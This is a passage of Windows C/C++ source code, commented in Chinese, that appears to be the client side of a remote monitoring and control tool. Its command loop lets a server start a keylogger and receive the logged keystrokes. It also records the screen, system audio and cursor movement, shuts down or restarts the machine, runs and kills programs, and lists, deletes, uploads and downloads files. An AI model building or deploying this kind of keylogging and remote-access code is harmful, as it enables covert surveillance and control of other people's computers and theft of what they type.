    if(!AuthenticateServer())
        return FALSE;
    if(!SendPacket(CMD_GET_MODE,NULL,0))
        return FALSE;
    WORD cmd=0;
    BYTE* payload=NULL;
    DWORD payloadLen=0;
    if(!RecvPacket(&cmd,&payload,&payloadLen))
    {
        if(payload)
            free(payload);
        return FALSE;
    }
    if(cmd!=CMD_MODE_RESULT)
    {
        if(payload)
            free(payload);
        return FALSE;
    }
    if(payloadLen!=1)
    {
        if(payload)
            free(payload);
        return FALSE;
    }
    g_server_mode = payload[0]-'0';
    free(payload);
    return TRUE;
}

static DWORD WINAPI ReconnectThread(LPVOID)
{
    while(g_reconnectRunning)
    {
        if(g_manualDisconnect)
        {
            break;
        }
        if(g_net_connected)
        {
            Sleep(5000);
            continue;
        }
        NetCleanup();
        if(NetInit(g_net_addr,g_net_port))
        {
            if(!DoHandshake())
            {
                NetCleanup();
                Sleep(5000);
                continue;
            }
            if(!StartRecvThread())
            {
                NetCleanup();
                Sleep(5000);
                continue;
            }
            g_lastHeartbeatRecv = GetTickCount();
            g_lastHeartbeatSend = GetTickCount();
            g_manualDisconnect = 0;
            PushMessage(CMD_NET_RECONNECTED,NULL,0);
            g_reconnectRunning = 0;
            break;
        }
        Sleep(5000);
    }
    return 0;
}

static void ClearAudioQueue()
{
    EnterCriticalSection(&g_audio_cs);
    while(!g_audioQueue.empty())
    {
        AUDIO_PACKET pkt =g_audioQueue.front();
        g_audioQueue.pop();
        free(pkt.data);
    }
    LeaveCriticalSection(&g_audio_cs);
}

static void ClearSystemAudioQueue()
{
    EnterCriticalSection(&g_sysAudio_cs);
    while(!g_sysAudioQueue.empty())
    {
        AUDIO_PACKET pkt =g_sysAudioQueue.front();
        g_sysAudioQueue.pop();
        free(pkt.data);
    }
    LeaveCriticalSection(&g_sysAudio_cs);
}

//开始采集系统声音
static int StartSystemAudioCapture()
{
    if(g_sysAudio.IsRecording())
        return 1;
    return g_sysAudio.Start(&g_sysAudioCallback,NULL)? 1 : 0;//正式发布
    // return g_sysAudio.Start(&g_sysAudioCallback,L"system_audio.wav")? 1 : 0;//调试阶段生成wav文件
}

//停止录制系统声音
static void StopSystemAudioCapture()
{
    g_sysAudio.Stop();
}

//发送进程列表
static BOOL SendProcessList()
{
    const char* procList = getAppProcesses();
    DWORD len = (procList && procList[0]) ? (DWORD)(strlen(procList) + 1) : 0;
    return SendPacket(CMD_PROCESS_LIST, (const BYTE*)procList, len);
}

//鼠标轨迹独立线程
DWORD WINAPI CursorTrackThread(LPVOID)
{
    POINT last = {-1,-1};
    while(g_cursorThreadRunning)
    {
        if(g_cursorTracking && g_net_connected)
        {
            POINT pt;
            if(GetCursorPos(&pt))
            {
                if(pt.x != last.x || pt.y != last.y)
                {
                    last = pt;
                    if(!SendCursorPosition(pt.x,pt.y))
                    {
                        static DWORD s_sendFailLog = 0;
                        DWORD nowFail = GetTickCount();
                        if(nowFail - s_sendFailLog >= 2000)
                        {
                            s_sendFailLog = nowFail;
                            LogDebug("鼠标轨迹上报失败 x=%d y=%d",pt.x,pt.y);
                        }
                    }
                    else
                    {
                        static DWORD s_cursorLogTick = 0;
                        static int s_cursorLogCount = 0;
                        s_cursorLogCount++;
                        DWORD nowTick = GetTickCount();
                        if(nowTick - s_cursorLogTick >= 1000)
                        {
                            s_cursorLogTick = nowTick;
                            LogDebug("鼠标轨迹上报 x=%d y=%d 本秒=%d 次",pt.x,pt.y,s_cursorLogCount);
                            s_cursorLogCount = 0;
                        }
                    }
                }
            }
        }
        Sleep(10);
    }
    return 0;
}

static void HeartbeatTick()
{
    DWORD now = GetTickCount();
    if(now - g_lastHeartbeatSend >= 30000)
    {
        if(!SendPacket(CMD_HEARTBEAT,NULL,0))
        {
            shutdown(g_net_socket,SD_BOTH);
        }
        g_lastHeartbeatSend = now;
    }
}

static void CheckHeartbeatTimeout()
{
    DWORD now = GetTickCount();
    if(!g_net_connected)
        return;
    if(now - g_lastHeartbeatRecv > 90000)
    {
        LogDebug("心跳超时");
        shutdown(g_net_socket,SD_BOTH);
    }
}

static DWORD WINAPI HeartbeatThread(LPVOID)
{
    while(g_heartbeatRunning)
    {
        if(g_net_connected)
        {
            HeartbeatTick();
            CheckHeartbeatTimeout();
        }
        Sleep(1000);
    }
    return 0;
}

static void StopP2P()
{
    InterlockedIncrement(&g_p2pSessionGeneration);
    InterlockedExchange(&g_p2pUdpRunning,0);
    SOCKET sock = g_p2pUdpSocket;
    g_p2pUdpSocket = INVALID_SOCKET;
    if(sock != INVALID_SOCKET)
    {
        closesocket(sock);
    }
    if(g_p2pUdpThread)
    {
        WaitForSingleObject(g_p2pUdpThread,2000);
        CloseHandle(g_p2pUdpThread);
        g_p2pUdpThread = NULL;
    }
    DWORD waitStart = GetTickCount();
    while(InterlockedCompareExchange(&g_p2pPunchThreadCount,0,0) > 0)
    {
        if(GetTickCount() - waitStart >= 2000)
        {
            LogDebug("P2P 打洞线程停止等待超时 计数=%ld", InterlockedCompareExchange(&g_p2pPunchThreadCount, 0, 0));
            break;
        }
        Sleep(10);
    }
    EnterCriticalSection(&g_p2pPeerCs);
    g_p2pPeers.clear();
    LeaveCriticalSection(&g_p2pPeerCs);
    g_p2pUdpPort = 0;
    g_p2pSelfId = 0;
    g_videoClientId = 0;
    InterlockedExchange(&g_p2pRegistered,0);
    InterlockedExchange64(&g_p2pPendingTargetId,0);
    InterlockedExchange(&g_p2pRegisterToken,0);
    LogDebug("P2P 已停止");
}

int StopAndFlushKeylogger(void)
{
    // 未运行则直接返回，视为"无需操作"而非错误
    if (!keylogger_is_running()) {
        return 0;
    }
    // 停止时不再生成持久化文件
    keylogger_enable_save_file(0);//0不生成keylog.txt，1生成
    int ret = keylogger_stop();
    if (ret != 0) {
        LogDebug("停止键盘记录异常, 错误码: %#X, 文件可能仍已生成", ret);
        return ret;
    }
    // 获取并发送缓存数据
    const char *data = NULL;
    size_t data_len = 0;
    if (keylogger_get_buffer(&data, &data_len) == 0) {
        if (data_len > MAX_MESSAGE_SIZE) {
            LogDebug("键盘记录丢弃: 长度=%zu 超过最大消息大小=%u",data_len, (unsigned)MAX_MESSAGE_SIZE);
        } else {
            SendPacket(CMD_KEYLOG_DATA, (BYTE *)data, (DWORD)data_len);
        }
        keylogger_free_buffer();
    }
    return 0;
}

static DWORD WINAPI RecvThread(LPVOID)
{
    while(g_recvRunning)
    {
        WORD cmd=0;
        BYTE* payload=NULL;
        DWORD payloadLen=0;
        if(!RecvPacket(&cmd, &payload, &payloadLen))
        {
            int err = WSAGetLastError();
            BOOL manual =InterlockedCompareExchange(&g_manualDisconnect,0,0) != 0;
            LogDebug("TCP 接收结束 ""原因=%s ""套接字=%llu ""WSA错误码=%d",manual ? "手动退出" : "网络错误",
                (unsigned long long)g_net_socket,err
            );
            g_net_connected = FALSE;
            if(IsRecording())
            {
                LogDebug("网络断开，停止桌面监控");
                StopRecord();
            }
            g_recvRunning = 0;
            g_cursorThreadRunning = 0;
            StopP2P();
            LogDebug("TCP 已断开：P2P 会话已重置");
            if(g_recvThread)
            {
                CloseHandle(g_recvThread);
                g_recvThread = NULL;
            }
            if(!g_manualDisconnect)
            {
                PushMessage(CMD_NET_DISCONNECTED,NULL,0);
                if(!g_reconnectRunning)
                {
                    g_reconnectRunning = 1;
                    PushMessage(CMD_NET_RECONNECTING,NULL,0);
                    g_reconnectThread =CreateThread(NULL,0,ReconnectThread,NULL,0,NULL);
                    if(!g_reconnectThread)
                    {
                        g_reconnectRunning = 0;
                        LogDebug("创建重连线程失败 错误码=%lu", GetLastError());
                    }
                }
            }
            break;
        }
        switch(cmd)
        {
            case CMD_P2P_SELF_INFO:
            {
                if(payloadLen == sizeof(P2P_SELF_INFO))
                {
                    P2P_SELF_INFO info;
                    memcpy(&info,payload,sizeof(info));
                    g_p2pSelfId = info.clientId;
                    g_videoClientId = info.clientId;
                    LogDebug("P2P 自身标识=%llu", g_p2pSelfId);
                    if(EnsureP2PStarted())
                    {
                        SendP2PRegister();
                    }
                }
                break;
            }
            case CMD_P2P_ENDPOINT:
            {
                if(!payload || payloadLen != sizeof(P2P_ENDPOINT_INFO))
                {
                    break;
                }
                P2P_ENDPOINT_INFO info;
                memcpy(&info,payload,sizeof(info));
                info.account[sizeof(info.account) - 1] = 0;
                info.ip[sizeof(info.ip) - 1] = 0;
                if(info.clientId == 0 || info.ip[0] == 0 || info.udpPort == 0)
                {
                    LogDebug("P2P 端点无效 标识=%llu IP地址=%s 端口=%u", info.clientId, info.ip, info.udpPort);
                    break;
                }
                BOOL needStartPunch = FALSE;
                EnterCriticalSection(&g_p2pPeerCs);
                auto it = g_p2pPeers.find(info.clientId);
                if(it == g_p2pPeers.end())
                {
                    P2P_PEER peer;
                    ZeroMemory(&peer,sizeof(peer));
                    peer.clientId = info.clientId;
                    peer.udpPort  = info.udpPort;
                    strncpy(peer.account,info.account,sizeof(peer.account) - 1);
                    strncpy(peer.ip,info.ip,sizeof(peer.ip) - 1);
                    peer.connected = FALSE;
                    peer.punching = FALSE;
                    peer.lastSeen = GetTickCount();
                    peer.punchStartTick = 0;
                    peer.lastPunchTick = 0;
                    g_p2pPeers[peer.clientId] = peer;
                    needStartPunch = TRUE;
                }
                else
                {
                    strncpy(it->second.account,info.account,sizeof(it->second.account) - 1);
                    it->second.account[sizeof(it->second.account) - 1] = '\0';
                    strncpy(it->second.ip,info.ip,sizeof(it->second.ip) - 1);
                    it->second.ip[sizeof(it->second.ip) - 1] = '\0';
                    it->second.udpPort = info.udpPort;
                    DWORD now = GetTickCount();
                    if(it->second.connected && now - it->second.lastSeen >= P2P_DIRECT_TIMEOUT_MS)
                    {
                        LogDebug("P2P 端点重置已过期 对端=%llu 空闲时长=%lu", info.clientId, now - it->second.lastSeen);
                        it->second.connected = FALSE;
                    }
                    if(!it->second.connected && !it->second.punching)
                    {
                        needStartPunch = TRUE;
                    }
                }
                LeaveCriticalSection(&g_p2pPeerCs);
                LogDebug("P2P 公网端点 标识=%llu IP地址=%s 端口=%u", info.clientId, info.ip, info.udpPort);
                if(needStartPunch)
                {
                    LogDebug("P2P 端点开始打洞 对端=%llu", info.clientId);
                    StartP2PPunch(info.clientId);
                }
                break;
            }
            case CMD_P2P_CLIENTS:
            {
                if(payloadLen % sizeof(P2P_CLIENT_INFO) != 0)
                {
                    break;
                }
                int count =payloadLen /sizeof(P2P_CLIENT_INFO);
                EnterCriticalSection(&g_p2pCs);
                g_p2pClients.clear();
                for(int i = 0; i < count; i++)
                {
                    P2P_CLIENT_INFO info;
                    memcpy(&info,payload +i * sizeof(P2P_CLIENT_INFO),sizeof(P2P_CLIENT_INFO));
                    info.account[sizeof(info.account) - 1] = 0;
                    g_p2pClients.push_back(info);
                }
                LeaveCriticalSection(&g_p2pCs);
                if(g_p2pNotifyWnd &&
                IsWindow(g_p2pNotifyWnd))
                {
                    PostMessage(g_p2pNotifyWnd,WM_P2P_CLIENT_LIST,0,0);
                }
                break;
            }
            case CMD_P2P_CLIENT_ONLINE:
            {
                if(!payload || payloadLen != sizeof(P2P_CLIENT_INFO))
                {
                    break;
                }
                P2P_CLIENT_INFO info;
                ZeroMemory(&info, sizeof(info));
                memcpy(&info,payload,sizeof(info));
                info.account[sizeof(info.account) - 1] = '\0';
                // 非法ID或者收到自己，直接忽略
                if(info.clientId == 0 || info.clientId == g_p2pSelfId)
                {
                    break;
                }
                BOOL found = FALSE;
                // ========================================================
                // 更新客户端在线列表
                // ========================================================
                EnterCriticalSection(&g_p2pCs);
                for(size_t i = 0;i < g_p2pClients.size();++i)
                {
                    if(g_p2pClients[i].clientId == info.clientId)
                    {
                        strncpy(g_p2pClients[i].account,info.account,sizeof(g_p2pClients[i].account) - 1);
                        g_p2pClients[i].account[sizeof(g_p2pClients[i].account) - 1] = '\0';
                        found = TRUE;
                        break;
                    }
                }
                if(!found)
                {
                    g_p2pClients.push_back(info);
                }
                LeaveCriticalSection(&g_p2pCs);
                LogDebug("P2P 客户端上线 标识=%llu 账号=%s 是否新客户端=%d",info.clientId,info.account,found ? 0 : 1);
                // ========================================================
                // 通知聊天窗口刷新在线人员列表
                // ========================================================
                if(g_p2pNotifyWnd && IsWindow(g_p2pNotifyWnd))
                {
                    PostMessage(g_p2pNotifyWnd,WM_P2P_CLIENT_LIST,0,0);
                }
                break;
            }
            case CMD_P2P_CLIENT_OFFLINE:
            {
                if(!payload || payloadLen != sizeof(P2P_CLIENT_ID))
                {
                    break;
                }
                P2P_CLIENT_ID offlineId = 0;
                memcpy(&offlineId,payload,sizeof(offlineId));
                if(offlineId == 0)
                {
                    break;
                }
                BOOL removed = FALSE;
                EnterCriticalSection(&g_p2pCs);
                for(auto it = g_p2pClients.begin();it != g_p2pClients.end();++it)
                {
                    if(it->clientId == offlineId)
                    {
                        g_p2pClients.erase(it);
                        removed = TRUE;
                        break;
                    }
                }
                LeaveCriticalSection(&g_p2pCs);
                EnterCriticalSection(&g_p2pPeerCs);
                auto peerIt = g_p2pPeers.find(offlineId);
                if(peerIt != g_p2pPeers.end())
                {
                    g_p2pPeers.erase(peerIt);
                }
                LeaveCriticalSection(&g_p2pPeerCs);
                LONGLONG pending =InterlockedCompareExchange64(&g_p2pPendingTargetId,0,0);
                if((P2P_CLIENT_ID)pending == offlineId)
                {
                    InterlockedCompareExchange64(&g_p2pPendingTargetId,0,pending);
                }
                LogDebug("P2P 客户端离线 标识=%llu 是否移除=%d", offlineId, removed);
                if(g_p2pNotifyWnd && IsWindow(g_p2pNotifyWnd))
                {
                    PostMessage(g_p2pNotifyWnd,WM_P2P_CLIENT_LIST,0,0);
                }
                break;
            }
            case CMD_P2P_CHAT:
            {
                if(!payload || payloadLen < sizeof(P2P_CHAT_HEADER))
                {
                    break;
                }
                P2P_CHAT_HEADER hdr;
                memcpy(&hdr,payload,sizeof(hdr));
                DWORD remain =payloadLen - sizeof(hdr);
                if(hdr.textLen == 0 || hdr.textLen > remain || hdr.textLen > 4096)
                {
                    break;
                }
                P2P_CHAT_MESSAGE msg;
                ZeroMemory(&msg,sizeof(msg));
                msg.senderId = hdr.senderId;
                GetP2PAccount(hdr.senderId,msg.senderAccount,sizeof(msg.senderAccount));
                if(msg.senderAccount[0] == 0)
                {
                    strcpy(msg.senderAccount,"未知用户");
                }
                memcpy(msg.text,payload + sizeof(hdr),hdr.textLen);
                msg.text[hdr.textLen] = 0;
                EnterCriticalSection(&g_p2pMsgCs);
                while(g_p2pMessages.size() >= 500)
                {
                    g_p2pMessages.pop();
                }
                g_p2pMessages.push(msg);
                LeaveCriticalSection(&g_p2pMsgCs);
                if(g_p2pNotifyWnd &&
                IsWindow(g_p2pNotifyWnd))
                {
                    PostMessage(g_p2pNotifyWnd,WM_P2P_CHAT_MESSAGE,0,0);
                }
                break;
            }
            case CMD_GAME_DOWNLOAD_BEGIN:
            {
                if (payloadLen >= sizeof(FILE_BEGIN_INFO))
                {
                    FILE_BEGIN_INFO* info = (FILE_BEGIN_INFO*)payload;
                    unsigned long long resumeOffset = info->offset;
                    if (info->fileSize == 0)
                    {
                        EnterCriticalSection(&g_csGameDlState);
                        g_gameDlState.isDownloading = false;
                        g_gameDlState.finished = false;
                        g_gameDlState.totalSize = 0;
                        g_gameDlState.recvSize = 0;
                        g_gameDlState.cachedSpeedMB = 0;
                        LeaveCriticalSection(&g_csGameDlState);
                        LogDebug("游戏下载失败：服务器文件大小为零");
                        break;
                    }
                    EnterCriticalSection(&g_csGameFile);
                    if (g_gameFile)
                    {
                        fclose(g_gameFile);
                        g_gameFile = NULL;
                    }
                    if (resumeOffset > 0)
                    {
                        g_gameFile =fopen(g_gameDlState.savePath,"r+b");
                        if (g_gameFile)
                        {
                            _fseeki64(g_gameFile,0,SEEK_END);
                            __int64 localSize =_ftelli64(g_gameFile);
                            if (localSize < 0 || (unsigned long long)localSize < resumeOffset)
                            {
                                fclose(g_gameFile);
                                g_gameFile = NULL;
                                resumeOffset = 0;
                                LogDebug("游戏续传无效：""本地大小=%lld 服务器续传位置=%llu，重新开始",(long long)localSize,info->offset);
                            }
                            else
                            {
                                _fseeki64(g_gameFile,(long long)resumeOffset,SEEK_SET);
                                LogDebug("游戏续传文件已打开：""本地大小=%lld 续传位置=%llu",(long long)localSize,resumeOffset);
                            }
                        }
                        else
                        {
                            resumeOffset = 0;
                            LogDebug("游戏续传文件打开失败，重新开始下载");
                        }
                    }
                    if (!g_gameFile)
                    {
                        g_gameFile =fopen(g_gameDlState.savePath,"wb");
                        resumeOffset = 0;
                        LogDebug("游戏下载创建新文件：%s",g_gameDlState.savePath);
                    }
                    LeaveCriticalSection(&g_csGameFile);
                    if (!g_gameFile)
                    {
                        EnterCriticalSection(&g_csGameDlState);
                        g_gameDlState.isDownloading = false;
                        g_gameDlState.finished = false;
                        g_gameDlState.cachedSpeedMB = 0;
                        LeaveCriticalSection(&g_csGameDlState);
                        LogDebug("游戏下载失败：无法打开 %s",g_gameDlState.savePath);
                        break;
                    }
                    EnterCriticalSection(&g_csGameDlState);
                    g_gameDlState.totalSize =info->fileSize;
                    g_gameDlState.recvSize =resumeOffset;
                    g_gameDlState.lastRecv =resumeOffset;
                    g_gameDlState.lastTick =GetTickCount();
                    g_gameDlState.cachedSpeedMB =0;
                    g_gameDlState.isDownloading =true;
                    g_gameDlState.finished =false;
                    LeaveCriticalSection(&g_csGameDlState);
                    LogDebug("游戏下载开始：%s ""文件大小=%llu 续传位置=%llu",g_gameDlState.savePath,info->fileSize,resumeOffset);
                }
                break;
            }
            case CMD_GAME_DOWNLOAD_DATA:
            {
                if (payloadLen > sizeof(FILE_DATA_HEADER))
                {
                    FILE_DATA_HEADER* hdr =(FILE_DATA_HEADER*)payload;
                    DWORD dataLen =payloadLen - sizeof(FILE_DATA_HEADER);
                    unsigned long long writeOffset =hdr->fileOffset;
                    unsigned long long newRecvSize =writeOffset;
                    BOOL writeOk = FALSE;
                    EnterCriticalSection(&g_csGameFile);
                    if (g_gameFile)
                    {
                        if (_fseeki64(g_gameFile,(long long)writeOffset,SEEK_SET) == 0)
                        {
                            size_t written =fwrite(payload + sizeof(FILE_DATA_HEADER),1,dataLen,g_gameFile);
                            if (written == dataLen)
                            {
                                newRecvSize =writeOffset + dataLen;
                                writeOk = TRUE;
                            }
                            else
                            {
                                LogDebug("写入文件失败：""偏移=%llu 期望写入=%u 实际写入=%llu",writeOffset,(unsigned)dataLen,(unsigned long long)written);
                            }
                        }
                        else
                        {
                            LogDebug("游戏下载定位文件失败：偏移=%llu",writeOffset);
                        }
                    }
                    LeaveCriticalSection(&g_csGameFile);
                    if (writeOk)
                    {
                        EnterCriticalSection(&g_csGameDlState);
                        if (newRecvSize > g_gameDlState.recvSize)
                        {
                            g_gameDlState.recvSize =newRecvSize;
                        }
                        LeaveCriticalSection(&g_csGameDlState);
                    }
                }
                break;
            }
            case CMD_GAME_DOWNLOAD_END:
            {
                unsigned long long actualSize = 0;
                // -------------------------------------
                // 1. 刷新并获取磁盘上的实际文件大小
                // -------------------------------------
                EnterCriticalSection(&g_csGameFile);
                if (g_gameFile)
                {
                    // 把 stdio 缓冲区中的数据真正刷新出去
                    fflush(g_gameFile);
                    // 移动到文件末尾，获取当前实际大小
                    if (_fseeki64(g_gameFile, 0, SEEK_END) == 0)
                    {
                        __int64 size = _ftelli64(g_gameFile);
                        if (size >= 0)
                        {
                            actualSize =(unsigned long long)size;
                        }
                    }
                    fclose(g_gameFile);
                    g_gameFile = NULL;
                }
                else
                {
                    // -------------------------------------
                    // 文件句柄已经关闭时，
                    // 重新打开文件获取实际大小
                    // -------------------------------------
                    FILE* fp =fopen(g_gameDlState.savePath,"rb");
                    if (fp)
                    {
                        if (_fseeki64(fp, 0, SEEK_END) == 0)
                        {
                            __int64 size =_ftelli64(fp);
                            if (size >= 0)
                            {
                                actualSize =(unsigned long long)size;
                            }
                        }
                        fclose(fp);
                    }
                }
                LeaveCriticalSection(&g_csGameFile);
                // -------------------------------------
                // 2. 更新下载状态
                // -------------------------------------
                EnterCriticalSection(&g_csGameDlState);
                unsigned long long totalSize =g_gameDlState.totalSize;
                g_gameDlState.isDownloading =false;
                g_gameDlState.cachedSpeedMB =0;
                // 以磁盘文件实际大小为准
                g_gameDlState.recvSize =actualSize;
                // -------------------------------------
                // 3. 只有实际文件大小完全一致，
                //    才认为下载真正完成
                // -------------------------------------
                if (totalSize > 0 && actualSize == totalSize)
                {
                    g_gameDlState.finished =true;
                }
                else
                {
                    g_gameDlState.finished =false;
                }
                bool finished =g_gameDlState.finished;
                LeaveCriticalSection(&g_csGameDlState);
                // -------------------------------------
                // 4. 输出日志
                // -------------------------------------
                if (finished)
                {
                    LogDebug(
                        "游戏下载完成：%s "
                        "实际大小=%llu 总大小=%llu",
                        g_gameDlState.savePath,
                        actualSize,
                        totalSize
                    );
                }
                else
                {
                    LogDebug(
                        "游戏下载未完成：%s "
                        "实际大小=%llu 总大小=%llu",
                        g_gameDlState.savePath,
                        actualSize,
                        totalSize
                    );
                }
                break;
            }
            case CMD_FILE_INFO_REQ:
            {
                char path[MAX_PATH]={0};
                memcpy(path,payload,std::min(payloadLen,(DWORD)(MAX_PATH-1)));
                unsigned long long fileSize = 0;
                FILE* fp=fopen(path,"rb");
                if(fp)
                {
                    _fseeki64(fp,0,SEEK_END);
                    fileSize =_ftelli64(fp);
                    fclose(fp);
                }
                SendPacket(CMD_FILE_INFO_ACK,(BYTE*)&fileSize,sizeof(fileSize));
                break;
            }
            case CMD_CLIENT_VERSION_DATA:
            {
                PushMessage(cmd,payload,payloadLen);
                break;
            }
            case CMD_HEARTBEAT:
                break;
            case CMD_HEARTBEAT_ACK:
            {
                g_lastHeartbeatRecv = GetTickCount();
                break;
            }
            case CMD_UPLOAD_QUERY_SIZE:
            {
                unsigned long long size = 0;
                if(payload &&
                payloadLen > 0)
                {
                    char path[MAX_PATH] = {0};
                    DWORD copyLen =std::min(payloadLen,(DWORD)(sizeof(path) - 1));
                    memcpy(path,payload,copyLen);
                    FILE* fp =fopen(path,"rb");
                    if(fp)
                    {
                        _fseeki64(fp,0,SEEK_END);
                        size =_ftelli64(fp);
                        fclose(fp);
                    }
                }
                SendPacket(CMD_UPLOAD_SIZE_ACK,(BYTE*)&size,sizeof(size));
                break;
            }
            case CMD_NOTIFY:
            case CMD_CONFIG:
            case CMD_TEXT:
                PushMessage(cmd,payload,payloadLen);
                break;
            case CMD_MODE_CHANGE:
                PushMessage(cmd,payload,payloadLen);
                break;
            case CMD_MODE_YCKZ:
            {
                if (payloadLen < 1 || payload == nullptr)
                {
                    LogDebug("CMD_MODE_YCKZ: 无效的数据包");
                    break;
                }
                int mode = payload[0] - '0';
                // LogDebug("收到远控模式切换指令: mode=%d", mode);
                switch (mode)
                {
                case 0:
                    shutdownPC();//关机
                    break;
                case 1:
                    restartPC();//重启
                    break;
                case 2:
                {
                    if (payloadLen < 3)
                    {
                        LogDebug("CMD_MODE_YCKZ mode=2: 数据包长度不足");
                        break;
                    }
                    const char* progPath = (const char*)(payload + 1);
                    size_t pathLen = strnlen(progPath, payloadLen - 1);
                    if (pathLen >= payloadLen - 1)
                    {
                        LogDebug("CMD_MODE_YCKZ mode=2: path 未正确以\\0终止");
                        break;
                    }
                    const char* progType = (const char*)(payload + 1 + pathLen + 1);
                    size_t remaining = payloadLen - 1 - pathLen - 1;
                    if (strnlen(progType, remaining) >= remaining)
                    {
                        LogDebug("CMD_MODE_YCKZ mode=2: type 未正确以\\0终止");
                        break;
                    }
                    runProgram(progPath, progType[0] ? progType : nullptr);
                    break;
                }
                case 3:
                {
                    SendProcessList();
                    break;
                }
                case 4:
                {
                    if (payloadLen < 2)
                    {
                        LogDebug("CMD_MODE_YCKZ mode=4: 数据包长度不足");
                        break;
                    }
                    const char* procName = (const char*)(payload + 1);
                    size_t remaining = payloadLen - 1;
                    if (strnlen(procName, remaining) >= remaining)
                    {
                        LogDebug("CMD_MODE_YCKZ mode=4: 进程名未正确以\\0终止");
                        break;
                    }
                    jsjc(procName);
                    break;
                }
                case 5:
                    scanOnce();//结束所有恶意进程
                    break;
                default:
                    LogDebug("未处理的模式: %d", mode);
                    break;
                }
                break;
            }
            case CMD_START_MONITOR:
            {
                g_useCamera = FALSE;
                if (g_udp_socket == INVALID_SOCKET)
                {
                    if (!InitUDP(g_net_addr, g_net_port))
                    {
                        LogDebug("CMD_START_MONITOR: InitUDP 失败");
                    }
                    else
                    {
                        LogDebug("CMD_START_MONITOR: UDP 重启成功 -> %s:%d", g_net_addr, g_net_port);
                    }
                }              
                if(IsRecording())
                {
                    StopRecord();
                }
                StartRecordEx("",0,1,NULL,0);
                PushMessage(cmd,payload,payloadLen);
                break;
            }
            case CMD_STOP_MONITOR:
            {
                LogDebug("停止监视命令 开始");
                if(IsRecording())
                {
                    StopRecord();
                }
                LogDebug("视频最终统计 已发送帧数=%llu 已发送包数=%llu", g_netStat.sentFrames, g_netStat.sentPackets);
                CloseUDPSocket();
                PushMessage(cmd,payload,payloadLen);
                break;
            }
            case CMD_FORCE_IDR:
            {
                InterlockedExchange(&g_forceIDR,1);
                break;
            }
            case CMD_PING:
            {
                // 收到 ping 立刻回 pong，别做任何额外处理，RTT 才准
                if(payload && payloadLen >= 4)
                {
                    DWORD serverTick = 0;
                    memcpy(&serverTick,payload,4);
                    DWORD buf[2];
                    buf[0] = serverTick;
                    buf[1] = GetTickCount();
                    SendPacket(CMD_PONG,(BYTE*)buf,sizeof(buf));
                }
                break;
            }
            case CMD_MOUSE_MOVE:
            {
                if (payloadLen >= sizeof(MOUSE_COORD))
                {
                    MOUSE_COORD* coord = (MOUSE_COORD*)payload;
                    ExecuteMouseMove(coord->x, coord->y);
                }
                break;
            }
            case CMD_MOUSE_LDOWN:
            {
                if (payloadLen >= sizeof(MOUSE_COORD))
                {
                    MOUSE_COORD* coord = (MOUSE_COORD*)payload;
                    ExecuteMouseLeftClick(coord->x, coord->y);
                }
                break;
            }
            case CMD_MOUSE_MDOWN:
            {
                if (payloadLen >= sizeof(MOUSE_COORD))
                {
                    MOUSE_COORD* coord = (MOUSE_COORD*)payload;
                    ExecuteMouseMiddleClick(coord->x, coord->y);
                }
                break;
            }
            case CMD_MOUSE_RDOWN:
            {
                if (payloadLen >= sizeof(MOUSE_COORD))
                {
                    MOUSE_COORD* coord = (MOUSE_COORD*)payload;
                    ExecuteMouseRightClick(coord->x, coord->y);
                }
                break;
            }
            case CMD_MOUSE_WHEEL:
            {
                if (payloadLen >= sizeof(MOUSE_WHEEL_INFO))
                {
                    MOUSE_WHEEL_INFO* wheel = (MOUSE_WHEEL_INFO*)payload;
                    ExecuteMouseWheel(wheel->x, wheel->y, wheel->delta);
                }
                break;
            }
            case CMD_JPJT_START:
            {
                if (keylogger_is_running()) {
                    break;
                }
                int ret = keylogger_start(NULL, NULL);
                if (ret == 0) {
                    // LogDebug("已启动！\n按 ESC 或点击「结束」保存记录。");
                } else {
                    char buf[128];
                    LogDebug(buf, sizeof(buf), "启动失败，错误码: %#X\n\n请确认以管理员权限运行。", ret);
                }
                break;
            }
            case CMD_JPJT_STOP:
                StopAndFlushKeylogger();
                break;
            case CMD_CURSOR_TRACK_START:
            {
                LogDebug("鼠标轨迹上报:收到开始命令 录制=%ld 线程运行=%ld",(long)g_running,(long)g_cursorThreadRunning);
                if(!g_running)
                {
                    LogDebug("鼠标轨迹上报:未在录制，忽略开始命令");
                    break;
                }
                // 线程可能已在运行，这里必须无条件置位，否则勾选后不上报
                g_cursorTracking = 1;
                g_lastCursorPos.x = -1;
                g_lastCursorPos.y = -1;
                if(!g_cursorThreadRunning)
                {
                    g_cursorThreadRunning = 1;
                    g_cursorThread = CreateThread(NULL,0,CursorTrackThread,NULL,0,NULL);
                    LogDebug("鼠标轨迹上报:线程已创建");
                }
                break;
            }
            case CMD_CURSOR_TRACK_STOP://停止鼠标监控
            {
                g_cursorTracking = 0;
                g_cursorThreadRunning = 0;
                if(g_cursorThread)
                {
                    WaitForSingleObject(g_cursorThread,INFINITE);
                    CloseHandle(g_cursorThread);
                    g_cursorThread = NULL;
                }
                break;
            }
            case CMD_DIR_DRIVES_REQ:
                SendDriveList();
                break;
            case CMD_DIR_LIST_REQ:
                HandleDirList(payload,payloadLen);
                break;
            case CMD_DIR_CREATE:
                HandleCreateFolder(payload,payloadLen);
                break;
            case CMD_DIR_DELETE:
                HandleDelete(payload,payloadLen);
                break;
            case CMD_DIR_RENAME:
                HandleRename(payload,payloadLen);
                break;
            case CMD_DIR_DOWNLOAD:
                HandleDownload(payload,payloadLen);
                break;
            case CMD_DIR_UPLOAD:
            {
                HandleUploadRequest(payload,payloadLen);
                break;
            }
            case CMD_EXE_VERSION_DATA:
            {
                ZeroMemory(g_exeUpdRemoteVer,sizeof(g_exeUpdRemoteVer));
                DWORD n = payloadLen;
                if(n > sizeof(g_exeUpdRemoteVer) - 1)
                    n = sizeof(g_exeUpdRemoteVer) - 1;
                if(payload && n > 0)
                    memcpy(g_exeUpdRemoteVer,payload,n);
                g_exeUpdRemoteVer[sizeof(g_exeUpdRemoteVer) - 1] = 0;
                LogDebug("[EXE更新] 服务端版本=%s 本地版本=%s",g_exeUpdRemoteVer,g_exeUpdLocalVer);
                if(g_exeUpdState == EXE_UPD_CHECKING)
                {
                    if(g_exeUpdLocalVer[0] && _stricmp(g_exeUpdLocalVer,g_exeUpdRemoteVer) != 0)
                    {
                        g_exeUpdState = EXE_UPD_DOWNLOADING;
                        g_exeUpdRecv = 0;
                        g_exeUpdTotal = 0;
                        g_exeUpdPercent = 0;
                        g_exeUpdStartTick = GetTickCount();
                        g_exeUpdLastDataTick = g_exeUpdStartTick;
                        LogDebug("[EXE更新] 发现新版本，请求下载 %s",EXE_UPD_FILE);
